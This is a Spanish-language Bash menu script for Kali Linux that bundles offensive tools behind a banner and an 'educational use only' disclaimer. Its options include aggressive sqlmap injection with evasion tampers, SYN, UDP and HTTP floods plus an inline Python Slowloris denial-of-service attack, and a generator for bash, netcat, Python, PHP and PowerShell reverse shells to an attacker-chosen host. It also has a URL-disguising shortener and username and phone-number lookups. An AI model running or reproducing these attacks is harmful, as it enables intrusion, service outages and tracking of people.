#!/usr/bin/env bash
# ═══════════════════════════════════════════════════════════════════
#  S C A N  -  V U L N  -  L I T E
#  Autor y programador: webwbhack
#
#  Script de reconocimiento y auditoría para Kali Linux.
#  Todos los archivos generados se guardan DENTRO de esta carpeta.
#  Uso: sudo ./scan-vuln-lite.sh
# ═══════════════════════════════════════════════════════════════════

# ── Confinamiento de rutas: nada fuera de esta carpeta ─────────────
SCRIPT_DIR="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"
OUT="$SCRIPT_DIR/output"
LOGS="$OUT/logs"
TMP="$SCRIPT_DIR/.tmp"
export HOME="$SCRIPT_DIR/.home"
export TMPDIR="$TMP"
mkdir -p "$OUT"/{sqlmap,nmap,recon,exif,userscan,ddos,dns,subdomains,whois,web,logs} \
         "$TMP" "$HOME/.local/share" "$HOME/.config" 2>/dev/null
cd "$SCRIPT_DIR" || exit 1

# ── Colores ────────────────────────────────────────────────────────
R=$'\e[1;31m'      # rojo
B=$'\e[38;5;18m'   # azul oscuro
G=$'\e[1;32m'      # verde
N=$'\e[0m'
D=$'\e[2m'

UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0 Safari/537.36"
INTERRUPTED=0
trap 'printf "\n"; printf "%s[!]%s Interrumpido por el usuario\n" "$R" "$N"; INTERRUPTED=1' INT

SUDO=""
[[ $EUID -ne 0 ]] && command -v sudo >/dev/null 2>&1 && SUDO="sudo"

declare -A PKG=(
  [sqlmap]=sqlmap [nmap]=nmap [whois]=whois [dig]=dnsutils [host]=dnsutils
  [exiftool]=libimage-exiftool-perl [arp-scan]=arp-scan [netdiscover]=netdiscover
  [hping3]=hping3 [nikto]=nikto [whatweb]=whatweb [gobuster]=gobuster
  [subfinder]=subfinder [dnsx]=dnsx [jq]=jq [curl]=curl [openssl]=openssl
  [ab]=apache2-utils [sherlock]=sherlock [sslscan]=sslscan
)

# ── Helpers ────────────────────────────────────────────────────────
msg()  { printf '%s[•]%s %s\n' "$G" "$N" "$*"; }
ok()   { printf '%s[+]%s %s\n' "$G" "$N" "$*"; }
err()  { printf '%s[-]%s %s\n' "$R" "$N" "$*"; }
warn() { printf '%s[!]%s %s\n' "$R" "$N" "$*"; }
ask()  { printf '%s > %s' "$G" "$N"; }
pause(){ printf '\n'; printf '%sPresiona ENTER para volver al menú...%s' "$D" "$N"; read -r _; }

stamp() { date +%F_%H%M%S; }

need_tool() {
  local bin pkg r
  for bin in "$@"; do
    command -v "$bin" >/dev/null 2>&1 && continue
    pkg="${PKG[$bin]:-$bin}"
    warn "Herramienta ausente: $bin  (paquete: $pkg)"
    printf '%s¿Instalar ahora? [s/N]: %s' "$G" "$N"
    read -r r
    if [[ ${r,,} == s* ]]; then
      $SUDO apt-get update -qq >/dev/null 2>&1
      $SUDO apt-get install -y "$pkg" >/dev/null 2>&1
      if command -v "$bin" >/dev/null 2>&1; then
        ok "$bin instalado"
      else
        err "No se pudo instalar $pkg"; return 1
      fi
    else
      return 1
    fi
  done
  return 0
}

read_url() {
  local u
  while :; do
    printf '%s > %sURL objetivo (http/https): ' "$G" "$N"; read -r u || return 1
    u="${u// /}"
    [[ -z $u ]] && { err "URL vacía"; continue; }
    [[ $u =~ ^https?://[^[:space:]]+$ ]] && { U_URL="$u"; return 0; }
    err "Formato inválido. Ej: http://dominio.com/index.php?id=1"
  done
}

read_host() {
  local h
  while :; do
    printf '%s > %sHost / IP / rango CIDR: ' "$G" "$N"; read -r h || return 1
    h="${h// /}"
    [[ -z $h ]] && { err "Valor vacío"; continue; }
    [[ $h =~ ^[A-Za-z0-9._:/-]+$ ]] && { U_HOST="$h"; return 0; }
    err "Formato inválido"
  done
}

read_domain() {
  local d
  while :; do
    printf '%s > %sDominio (ej: ejemplo.com): ' "$G" "$N"; read -r d || return 1
    d="${d#http://}"; d="${d#https://}"; d="${d%%/*}"
    [[ -z $d ]] && { err "Dominio vacío"; continue; }
    [[ $d =~ ^([A-Za-z0-9]([A-Za-z0-9-]*[A-Za-z0-9])?\.)+[A-Za-z]{2,}$ ]] && { U_DOM="$d"; return 0; }
    err "Dominio inválido"
  done
}

host_from_url() {
  local u="$1"
  u="${u#http://}"; u="${u#https://}"; u="${u%%/*}"; u="${u%%\?*}"
  [[ $u == *:* ]] && u="${u%%:*}"
  printf '%s' "$u"
}

# ── Logo / cabecera ────────────────────────────────────────────────
logo() {
  printf '%s' "$R"
  cat <<'EOF'
   ███████╗ ██████╗ █████╗ ███╗   ██╗
   ██╔════╝██╔════╝██╔══██╗████╗  ██║
   ███████╗██║     ███████║██╔██╗ ██║
   ╚════██║██║     ██╔══██║██║╚██╗██║
   ███████║╚██████╗██║  ██║██║ ╚████║
   ╚══════╝ ╚═════╝╚═╝  ╚═╝╚═╝  ╚═══╝
EOF
  printf '%s' "$B"
  cat <<'EOF'
   ██╗   ██╗██╗   ██╗██╗     ███╗   ██╗
   ██║   ██║██║   ██║██║     ████╗  ██║
   ██║   ██║██║   ██║██║     ██╔██╗ ██║
   ╚██╗ ██╔╝██║   ██║██║     ██║╚██╗██║
    ╚████╔╝ ╚██████╔╝███████╗██║ ╚████║
     ╚═══╝   ╚═════╝ ╚══════╝╚═╝  ╚═══╝
EOF
  printf '%s' "$G"
  cat <<'EOF'
   ██╗     ██╗████████╗███████╗
   ██║     ██║╚══██╔══╝██╔════╝
   ██║     ██║   ██║   █████╗
   ██║     ██║   ██║   ██╔══╝
   ███████╗██║   ██║   ███████╗
   ╚══════╝╚═╝   ╚═╝   ╚══════╝
EOF
  printf '%s' "$N"
  printf '\n   %sautor y programador: %swebwbhack%s\n' "$D" "$G" "$N"
  printf '   %sreconocimiento  ·  explotación  ·  auditoría web%s\n' "$B" "$N"
  printf '   %sscript hecho con fines educativos: úsalo solo sobre sistemas%s\n' "$D" "$N"
  printf '   %spropios o con autorización expresa del propietario.%s\n\n' "$D" "$N"
}

item() { printf '   %s[%s%02d%s]%s %s%s%s\n' "$R" "$G" "$1" "$R" "$N" "$B" "$2" "$N"; }

menu() {
  clear
  logo
  printf '   %s[%s • • %s]%s %sELIJE UNA OPCION%s %s[%s  • •  %s]%s\n\n' \
         "$R" "$G" "$R" "$N" "$G" "$N" "$R" "$G" "$R" "$N"
  item 1  "INYECCION SQL (Sqlmap)"
  item 2  "PING (Nmap)"
  item 3  "BUSCAR USERNAME (UserScan)"
  item 4  "ATAQUE DOS/DDOS A SITIO WEB"
  item 5  "EXTRAER DATOS DE UNA IMAGEN (Exif)"
  item 6  "VER MI IP PRIVADA/PUBLICA"
  item 7  "VER DISPOSITIVOS CONECTADOS EN MI RED WIFI"
  item 8  "EXTRAER INFORMACION DE UNA IP"
  item 9  "OBTENER INFORMACION DE UN NUMERO TELEFONICO"
  item 10 "ESCANEAR URL (Nmap)"
  item 11 "RECOPILAR INFORMACION DE UN DOMINIO"
  item 12 "OBTENER SUBDOMINIOS DE SITIO WEB"
  item 13 "VER REGISTRO DE DOMINIOS"
  item 14 "VER REGISTROS DE DNS DE UN DOMINIO"
  item 15 "CAMUFLAR URL"
  item 16 "ESCANEO DE PUERTOS Y SERVICIOS (Nmap)"
  item 17 "BUSCAR DIRECTORIOS Y ARCHIVOS OCULTOS (Gobuster)"
  item 18 "ANALIZAR CABECERAS Y TECNOLOGIAS WEB"
  item 19 "ESCANEO DE VULNERABILIDADES WEB (Nikto)"
  item 20 "GENERAR REVERSE SHELLS"
  item 21 "ANALIZAR CERTIFICADO SSL/TLS"
  printf '\n'
  item 0  "Salir"
  printf '\n'
}

# ── [01] Inyección SQL ─────────────────────────────────────────────
f01_sqli() {
  need_tool sqlmap || { pause; return; }
  read_url || return
  local s out log
  s=$(stamp); out="$OUT/sqlmap/$s"; log="$LOGS/sqlmap_$s.log"; mkdir -p "$out"
  { printf 'Objetivo: %s\nFecha: %s\n\n' "$U_URL" "$s"; } > "$log"
  msg "sqlmap en marcha (level 5 / risk 3 / random-agent). Ctrl+C para cortar."
  sqlmap -u "$U_URL" --batch --random-agent --level=5 --risk=3 \
         --tamper=space2comment,randomcase --crawl=2 \
         --output-dir="$out" 2>&1 | tee -a "$log"
  ok "Resultados: $out"; ok "Log: $log"
}

# ── [02] Ping con Nmap ─────────────────────────────────────────────
f02_ping() {
  need_tool nmap || { pause; return; }
  read_host || return
  local s log
  s=$(stamp); log="$LOGS/ping_$s.log"
  msg "Descubrimiento de host con Nmap..."
  nmap -sn -PE -PP -PS21,22,25,80,443,3389 -PA80,443 --reason "$U_HOST" \
       2>&1 | tee "$log"
  ok "Log: $log"
}

# ── [03] Búsqueda de username ──────────────────────────────────────
f03_userscan() {
  local user
  printf '%s > %sUsername a buscar: ' "$G" "$N"; read -r user
  [[ -z $user ]] && { err "Username vacío"; pause; return; }
  local s out log
  s=$(stamp); out="$OUT/userscan/$user"; log="$LOGS/userscan_${user}_$s.log"
  mkdir -p "$out"
  msg "Buscando '$user' en plataformas..."
  if command -v sherlock >/dev/null 2>&1; then
    sherlock "$user" --folderoutput "$out" --timeout 12 2>&1 | tee "$log"
  else
    local sites=(
      "GitHub|https://github.com/{}"
      "GitLab|https://gitlab.com/{}"
      "Instagram|https://www.instagram.com/{}/"
      "Twitter/X|https://x.com/{}"
      "Reddit|https://www.reddit.com/user/{}"
      "TikTok|https://www.tiktok.com/@{}"
      "Pinterest|https://www.pinterest.com/{}/"
      "Telegram|https://t.me/{}"
      "Medium|https://medium.com/@{}"
      "DevTo|https://dev.to/{}"
      "HackerNews|https://news.ycombinator.com/user?id={}"
      "Twitch|https://www.twitch.tv/{}"
      "Steam|https://steamcommunity.com/id/{}"
      "SoundCloud|https://soundcloud.com/{}"
      "Behance|https://www.behance.net/{}"
      "Flickr|https://www.flickr.com/people/{}"
      "DockerHub|https://hub.docker.com/u/{}"
      "Bitbucket|https://bitbucket.org/{}/"
    )
    local entry name url code
    for entry in "${sites[@]}"; do
      name="${entry%%|*}"; url="${entry#*|}"
      url="${url//\{\}/$user}"
      code=$(curl -s -o /dev/null -L --max-time 12 -A "$UA" \
                  -w '%{http_code}' "$url" 2>/dev/null)
      if [[ $code == 200 ]]; then
        printf '%s[+] %s FOUND %s %s\n' "$G" "$name" "$url" "$N"
        printf 'FOUND  %s  %s\n' "$name" "$url" >> "$log"
      elif [[ $code == 404 ]]; then
        printf '%s[-] %s no existe%s\n' "$R" "$name" "$N"
      else
        printf '%s[?] %s estado %s%s\n' "$B" "$name" "$code" "$N"
      fi
      [[ $INTERRUPTED -eq 1 ]] && break
    done
  fi
  ok "Log: $log"
}

# ── [04] DoS / DDoS ────────────────────────────────────────────────
f04_ddos() {
  printf '\n   %s[1]%s SYN flood (hping3)\n   %s[2]%s UDP flood (hping3)\n' "$G" "$N" "$G" "$N"
  printf '   %s[3]%s HTTP flood (ab)\n   %s[4]%s Slowloris (python3)\n\n' "$G" "$N" "$G" "$N"
  printf '%s > %sModo: ' "$G" "$N"; read -r mode
  printf '%s > %sHost o URL objetivo: ' "$G" "$N"; read -r tgt
  [[ -z $tgt ]] && { err "Objetivo vacío"; pause; return; }
  local h; h=$(host_from_url "$tgt")
  local s log; s=$(stamp); log="$LOGS/ddos_${h}_$s.log"
  { printf 'Objetivo: %s\nModo: %s\n' "$tgt" "$mode"; } > "$log"
  case "$mode" in
    1)
      need_tool hping3 || { pause; return; }
      msg "SYN flood contra $h:80 — Ctrl+C para detener"
      $SUDO hping3 -S --flood -V -p 80 "$h" 2>&1 | tee -a "$log"
      ;;
    2)
      need_tool hping3 || { pause; return; }
      msg "UDP flood contra $h:80 — Ctrl+C para detener"
      $SUDO hping3 --udp --flood -p 80 "$h" 2>&1 | tee -a "$log"
      ;;
    3)
      need_tool ab || { pause; return; }
      [[ $tgt != http* ]] && tgt="http://$tgt"
      msg "HTTP flood (20000 peticiones, 500 concurrentes)"
      ab -n 20000 -c 500 -k "$tgt" 2>&1 | tee -a "$log"
      ;;
    4)
      msg "Slowloris contra $h:80 — Ctrl+C para detener"
      python3 - "$h" <<'PY' 2>&1 | tee -a "$log"
import socket, sys, random, time
host, port = sys.argv[1], 80
socks = []
print(f"[+] Slowloris -> {host}:{port}")
for i in range(400):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(6); s.connect((host, port))
        s.send(f"GET /?{random.randint(0,9999)} HTTP/1.1\r\n".encode())
        s.send(f"Host: {host}\r\n".encode())
        s.send(b"User-Agent: Mozilla/5.0\r\n")
        s.send(b"Accept-language: en-US,en;q=0.5\r\n")
        socks.append(s)
    except Exception:
        pass
print(f"[+] {len(socks)} conexiones abiertas")
while True:
    for s in list(socks):
        try: s.send(b"X-a: keep-alive\r\n")
        except Exception: socks.remove(s)
    time.sleep(12)
    print(f"[*] mantenidas: {len(socks)}")
PY
      ;;
    *) err "Modo inválido" ;;
  esac
  ok "Log: $log"
}

# ── [05] EXIF ──────────────────────────────────────────────────────
f05_exif() {
  need_tool exiftool || { pause; return; }
  local f
  printf '%s > %sRuta de la imagen: ' "$G" "$N"; read -r f
  f="${f#\'}"; f="${f%\'}"; f="${f/#\~/$HOME}"
  [[ -f $f ]] || { err "Archivo no encontrado: $f"; pause; return; }
  local s out; s=$(stamp); out="$OUT/exif/exif_$(basename "$f" .jpg)_$s.txt"
  exiftool -a -u -g1 -s "$f" > "$out" 2>&1
  cat "$out"
  ok "Guardado en: $out"
}

# ── [06] Mi IP ─────────────────────────────────────────────────────
f06_ip() {
  msg "Interfaces y direcciones locales:"
  ip -br -c a 2>/dev/null || ip -br a
  printf '\n'
  msg "IP privada principal:"
  ip -o -4 addr show scope global | awk '{print "   " $4}'
  printf '\n'
  msg "IP pública:"
  local pub
  for u in https://ifconfig.me/ip https://api.ipify.org https://icanhazip.com; do
    pub=$(curl -s --max-time 8 "$u" 2>/dev/null)
    [[ -n $pub ]] && { printf '   %s%s%s\n' "$G" "$pub" "$N"; break; }
  done
  [[ -z $pub ]] && err "Sin conexión a internet o bloqueado"
  printf '\n'
  msg "Ruta por defecto:"
  ip route show default
}

# ── [07] Dispositivos en la red ────────────────────────────────────
f07_lan() {
  local cidr
  cidr=$(ip -o -4 addr show scope global | awk '{print $4}' | head -n1)
  [[ -z $cidr ]] && { err "No se detectó red local"; pause; return; }
  msg "Barriendo la red local $cidr (requiere root)"
  if command -v arp-scan >/dev/null 2>&1; then
    $SUDO arp-scan --localnet 2>&1 | tee "$LOGS/lan_$(stamp).log"
  elif command -v nmap >/dev/null 2>&1; then
    $SUDO nmap -sn "$cidr" 2>&1 | tee "$LOGS/lan_$(stamp).log"
  else
    need_tool arp-scan || { pause; return; }
    $SUDO arp-scan --localnet 2>&1 | tee "$LOGS/lan_$(stamp).log"
  fi
  printf '\n'
  msg "Tabla ARP / vecinos:"
  ip neigh show
}

# ── [08] Info de una IP ────────────────────────────────────────────
f08_ipinfo() {
  local ip
  printf '%s > %sIP objetivo: ' "$G" "$N"; read -r ip
  [[ $ip =~ ^([0-9]{1,3}\.){3}[0-9]{1,3}$ ]] || { err "IP inválida"; pause; return; }
  local out; out="$OUT/recon/ip_${ip}_$(stamp).txt"
  { msg "Geolocalización:"
    curl -s --max-time 10 "http://ip-api.com/json/$ip?fields=status,country,regionName,city,zip,lat,lon,timezone,isp,org,as,reverse,mobile,proxy,hosting,query" | tee "$out"
    printf '\n'
    msg "Whois / netblock:"
    if command -v whois >/dev/null 2>&1; then whois "$ip" | tee -a "$out"; else err "whois no instalado"; fi
    printf '\n'
    msg "Reverse DNS:"
    dig +short -x "$ip" | tee -a "$out"
  } 2>&1
  ok "Guardado en: $out"
}

# ── [09] Info de teléfono ──────────────────────────────────────────
f09_phone() {
  local num
  printf '%s > %sNúmero (formato internacional, ej: +34600123456): ' "$G" "$N"; read -r num
  num="${num// /}"
  [[ $num =~ ^\+?[0-9]{6,15}$ ]] || { err "Número inválido"; pause; return; }
  local log; log="$LOGS/phone_${num//+/}_$(stamp).log"
  if ! python3 -c 'import phonenumbers' 2>/dev/null; then
    warn "Falta el módulo phonenumbers"
    printf '%s¿Instalar? [s/N]: %s' "$G" "$N"; read -r r
    if [[ ${r,,} == s* ]]; then
      $SUDO apt-get install -y python3-phonenumbers >/dev/null 2>&1 || \
        pip3 install phonenumbers --break-system-packages >/dev/null 2>&1
    fi
  fi
  if python3 -c 'import phonenumbers' 2>/dev/null; then
    python3 - "$num" <<'PY' 2>&1 | tee "$log"
import sys
import phonenumbers
from phonenumbers import carrier, geocoder, timezone
raw = sys.argv[1]
try:
    n = phonenumbers.parse(raw, None)
except Exception as e:
    print(f"[-] No se pudo parsear: {e}"); sys.exit(0)
print(f"[+] Válido      : {phonenumbers.is_valid_number(n)}")
print(f"[+] Posible     : {phonenumbers.is_possible_number(n)}")
print(f"[+] País        : {geocoder.description_for_number(n, 'es')}")
print(f"[+] Región      : {geocoder.description_for_number(n, 'en')}")
print(f"[+] Operador    : {carrier.name_for_number(n, 'es') or 'desconocido'}")
print(f"[+] Zona horaria: {', '.join(timezone.time_zones_for_number(n))}")
print(f"[+] E.164       : {phonenumbers.format_number(n, phonenumbers.PhoneNumberFormat.E164)}")
print(f"[+] Nacional    : {phonenumbers.format_number(n, phonenumbers.PhoneNumberFormat.NATIONAL)}")
print(f"[+] Internac.   : {phonenumbers.format_number(n, phonenumbers.PhoneNumberFormat.INTERNATIONAL)}")
PY
  else
    err "Sin phonenumbers: solo se puede abrir búsqueda manual"
  fi
  printf '\n'
  msg "Búsqueda manual:"
  printf '   https://www.google.com/search?q=%%22%s%%22\n' "$num"
  printf '   https://www.truecaller.com/search/es/%s\n' "${num//+/}"
  ok "Log: $log"
}

# ── [10] Escanear URL ──────────────────────────────────────────────
f10_urlscan() {
  need_tool nmap || { pause; return; }
  read_url || return
  local h; h=$(host_from_url "$U_URL")
  local s log; s=$(stamp); log="$LOGS/urlscan_${h}_$s.log"
  msg "Escaneando $h (versiones + scripts por defecto)"
  nmap -sV -sC -A -T4 --reason "$h" -oA "$OUT/nmap/url_${h}_$s" 2>&1 | tee "$log"
  ok "Resultados: $OUT/nmap/url_${h}_$s.*"
}

# ── [11] Recon de dominio ──────────────────────────────────────────
f11_domain() {
  need_tool whois dig || { pause; return; }
  read_domain || return
  local s out; s=$(stamp); out="$OUT/recon/domain_${U_DOM}_$s.txt"
  {
    msg "WHOIS"
    whois "$U_DOM"
    printf '\n'
    msg "Registros DNS principales"
    dig +short A "$U_DOM"; dig +short AAAA "$U_DOM"; dig +short MX "$U_DOM"
    dig +short NS "$U_DOM"; dig +short TXT "$U_DOM"
    printf '\n'
    msg "Servidores / IPs resueltas"
    host "$U_DOM"
  } 2>&1 | tee "$out"
  if command -v whatweb >/dev/null 2>&1; then
    printf '\n'; msg "Tecnologías detectadas:"
    whatweb -a 3 "http://$U_DOM" 2>&1 | tee -a "$out"
  fi
  ok "Guardado en: $out"
}

# ── [12] Subdominios ───────────────────────────────────────────────
f12_subdomains() {
  read_domain || return
  local s out; s=$(stamp); out="$OUT/subdomains/${U_DOM}_$s.txt"
  msg "Recolectando subdominios de $U_DOM"
  : > "$out"
  if command -v subfinder >/dev/null 2>&1; then
    subfinder -d "$U_DOM" -silent 2>/dev/null | tee -a "$out"
  fi
  msg "Consultando crt.sh (Certificate Transparency)"
  curl -s --max-time 45 "https://crt.sh/?q=%25.$U_DOM&output=json" \
    | jq -r '.[].name_value' 2>/dev/null \
    | tr ',' '\n' | sed 's/\*\.//g' | sort -u | tee -a "$out"
  local count; count=$(sort -u "$out" | grep -c . )
  ok "Total únicos: $count"
  ok "Guardado en: $out"
}

# ── [13] Registro de dominio ───────────────────────────────────────
f13_registry() {
  need_tool whois || { pause; return; }
  read_domain || return
  local out; out="$OUT/whois/${U_DOM}_$(stamp).txt"
  whois "$U_DOM" 2>&1 | tee "$out"
  printf '\n'
  msg "Fechas relevantes:"
  grep -iE 'creat|expir|updat|registrar:' "$out" | sed 's/^/   /'
  ok "Guardado en: $out"
}

# ── [14] DNS ───────────────────────────────────────────────────────
f14_dns() {
  need_tool dig || { pause; return; }
  read_domain || return
  local out; out="$OUT/dns/${U_DOM}_$(stamp).txt"
  local t
  for t in A AAAA MX NS TXT SOA CNAME CAA SRV DS; do
    printf '\n%s══ %s ══%s\n' "$G" "$t" "$N"
    dig +noall +answer "$U_DOM" "$t" 2>&1 | sed 's/^/   /'
  done | tee "$out"
  printf '\n'
  msg "Servidores autoritativos:"
  dig +short NS "$U_DOM" | sed 's/^/   /'
  ok "Guardado en: $out"
}

# ── [15] Camuflar URL ──────────────────────────────────────────────
f15_shorten() {
  read_url || return
  printf '\n'
  msg "Acortadores:"
  local s
  s=$(curl -s --max-time 15 -A "$UA" "https://tinyurl.com/api-create.php?url=$U_URL")
  [[ -n $s ]] && printf '   tinyurl   : %s%s%s\n' "$G" "$s" "$N"
  s=$(curl -s --max-time 15 -A "$UA" "https://is.gd/create.php?format=simple&url=$U_URL")
  [[ -n $s ]] && printf '   is.gd     : %s%s%s\n' "$G" "$s" "$N"
  s=$(curl -s --max-time 15 -A "$UA" "https://v.gd/create.php?format=simple&url=$U_URL")
  [[ -n $s ]] && printf '   v.gd      : %s%s%s\n' "$G" "$s" "$N"
  printf '\n'
  msg "URL codificada:"
  printf '   %s\n' "$(python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1],safe=""))' "$U_URL")"
  printf '\n'
  msg "Dominio sobre IP (bypass DNS):"
  local h; h=$(host_from_url "$U_URL")
  local ip; ip=$(dig +short A "$h" | head -n1)
  [[ -n $ip ]] && printf '   %s\n' "${U_URL/$h/$ip}"
}

# ── [16] Puertos ───────────────────────────────────────────────────
f16_ports() {
  need_tool nmap || { pause; return; }
  read_host || return
  printf '%s > %s[1] top 1000  [2] completo 65535: ' "$G" "$N"; read -r m
  local s; s=$(stamp)
  if [[ $m == 2 ]]; then
    msg "Escaneo completo (lento)"
    $SUDO nmap -sS -sV -T4 -p- --min-rate 3000 --reason "$U_HOST" \
      -oA "$OUT/nmap/full_$s" 2>&1 | tee "$LOGS/ports_$s.log"
  else
    msg "Escaneo de los 1000 puertos más comunes"
    $SUDO nmap -sS -sV -T4 --top-ports 1000 --reason "$U_HOST" \
      -oA "$OUT/nmap/top_$s" 2>&1 | tee "$LOGS/ports_$s.log"
  fi
  ok "Resultados: $OUT/nmap/*_$s.*"
}

# ── [17] Directorios ───────────────────────────────────────────────
f17_dirs() {
  need_tool gobuster || { pause; return; }
  read_url || return
  local wl=""
  for w in /usr/share/wordlists/dirb/common.txt \
           /usr/share/seclists/Discovery/Web-Content/common.txt \
           /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt; do
    [[ -f $w ]] && { wl="$w"; break; }
  done
  [[ -z $wl ]] && { err "No hay wordlist. Instala wordlists o seclists."; pause; return; }
  local h; h=$(host_from_url "$U_URL")
  local out; out="$OUT/web/dirs_${h}_$(stamp).txt"
  msg "Wordlist: $wl"
  gobuster dir -u "$U_URL" -w "$wl" -t 40 -k --no-error -o "$out" 2>&1 | tail -n 40
  ok "Guardado en: $out"
}

# ── [18] Cabeceras / tecnologías ───────────────────────────────────
f18_headers() {
  read_url || return
  local out; out="$OUT/web/headers_$(stamp).txt"
  {
    msg "Cabeceras HTTP"
    curl -sIL -A "$UA" --max-time 20 "$U_URL"
    printf '\n'
    msg "Métodos permitidos"
    curl -s -X OPTIONS -i -A "$UA" --max-time 20 "$U_URL" | head -n 20
  } 2>&1 | tee "$out"
  printf '\n'
  if command -v whatweb >/dev/null 2>&1; then
    msg "Tecnologías:"
    whatweb -a 3 "$U_URL" 2>&1 | tee -a "$out"
  else
    warn "whatweb no instalado (opcional)"
  fi
  printf '\n'
  msg "Análisis rápido de seguridad de cabeceras:"
  for hh in Strict-Transport-Security Content-Security-Policy X-Frame-Options X-Content-Type-Options Referrer-Policy; do
    if grep -qi "^$hh" "$out"; then printf '   %s[OK] %s%s\n' "$G" "$hh" "$N"
    else printf '   %s[--] %s ausente%s\n' "$R" "$hh" "$N"; fi
  done
  ok "Guardado en: $out"
}

# ── [19] Nikto ─────────────────────────────────────────────────────
f19_nikto() {
  need_tool nikto || { pause; return; }
  read_url || return
  local h; h=$(host_from_url "$U_URL")
  local out; out="$OUT/web/nikto_${h}_$(stamp).txt"
  msg "Nikto en marcha (puede tardar)"
  nikto -h "$U_URL" -Tuning 123bde -o "$out" -Format txt 2>&1 | tail -n 60
  ok "Guardado en: $out"
}

# ── [20] Reverse shells ────────────────────────────────────────────
f20_shell() {
  local ip port
  printf '%s > %sTu IP (LHOST): ' "$G" "$N"; read -r ip
  printf '%s > %sPuerto (LPORT): ' "$G" "$N"; read -r port
  [[ -z $ip || -z $port ]] && { err "Datos incompletos"; pause; return; }
  printf '\n%s── BASH ──%s\n' "$B" "$N"
  printf 'bash -i >& /dev/tcp/%s/%s 0>&1\n' "$ip" "$port"
  printf '\n%s── NC ──%s\n' "$B" "$N"
  printf 'rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc %s %s > /tmp/f\n' "$ip" "$port"
  printf '\n%s── PYTHON3 ──%s\n' "$B" "$N"
  printf "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"%s\",%s));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'\n" "$ip" "$port"
  printf '\n%s── PHP ──%s\n' "$B" "$N"
  printf 'php -r '\''$sock=fsockopen("%s",%s);exec("/bin/sh -i <&3 >&3 2>&3");'\''\n' "$ip" "$port"
  printf '\n%s── POWERSHELL ──%s\n' "$B" "$N"
  printf '$c=New-Object System.Net.Sockets.TCPClient("%s",%s);$s=$c.GetStream();[byte[]]$b=0..65535|%%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object System.Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+"PS "+(pwd).Path+"> ";$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()\n' "$ip" "$port"
  printf '\n'
  msg "Escucha con: nc -lvnp $port"
}

# ── [21] SSL/TLS ───────────────────────────────────────────────────
f21_ssl() {
  local h
  read_host || return
  h="$U_HOST"
  local out; out="$OUT/web/ssl_${h}_$(stamp).txt"
  {
    msg "Certificado de $h:443"
    openssl s_client -connect "$h:443" -servername "$h" </dev/null 2>/dev/null \
      | openssl x509 -noout -subject -issuer -dates -serial -fingerprint -sha256 2>/dev/null
    printf '\n'
    msg "Protocolos soportados"
    for p in tls1 tls1_1 tls1_2 tls1_3; do
      if openssl s_client -connect "$h:443" -servername "$h" -"$p" </dev/null 2>/dev/null | grep -q 'Cipher is'; then
        printf '   %s[OK] %s%s\n' "$G" "$p" "$N"
      else
        printf '   %s[--] %s no soportado%s\n' "$R" "$p" "$N"
      fi
    done
  } 2>&1 | tee "$out"
  printf '\n'
  if command -v sslscan >/dev/null 2>&1; then
    msg "sslscan:"
    sslscan --no-colour "$h" 2>&1 | tee -a "$out" | head -n 40
  else
    warn "sslscan no instalado (opcional)"
  fi
  ok "Guardado en: $out"
}

# ── Bucle principal ────────────────────────────────────────────────
main() {
  while :; do
    INTERRUPTED=0
    menu
    printf '%s > %sOpción: ' "$G" "$N"
    if ! read -r opt; then printf '\n'; break; fi
    case "$opt" in
      1)  clear; f01_sqli ;;
      2)  clear; f02_ping ;;
      3)  clear; f03_userscan ;;
      4)  clear; f04_ddos ;;
      5)  clear; f05_exif ;;
      6)  clear; f06_ip ;;
      7)  clear; f07_lan ;;
      8)  clear; f08_ipinfo ;;
      9)  clear; f09_phone ;;
      10) clear; f10_urlscan ;;
      11) clear; f11_domain ;;
      12) clear; f12_subdomains ;;
      13) clear; f13_registry ;;
      14) clear; f14_dns ;;
      15) clear; f15_shorten ;;
      16) clear; f16_ports ;;
      17) clear; f17_dirs ;;
      18) clear; f18_headers ;;
      19) clear; f19_nikto ;;
      20) clear; f20_shell ;;
      21) clear; f21_ssl ;;
      00|0) clear; ok "Saliendo..."; exit 0 ;;
      "") ;;
      *) err "Opción no válida: $opt"; sleep 1 ;;
    esac
    [[ ${INTERRUPTED:-0} -eq 1 ]] || pause
  done
}

main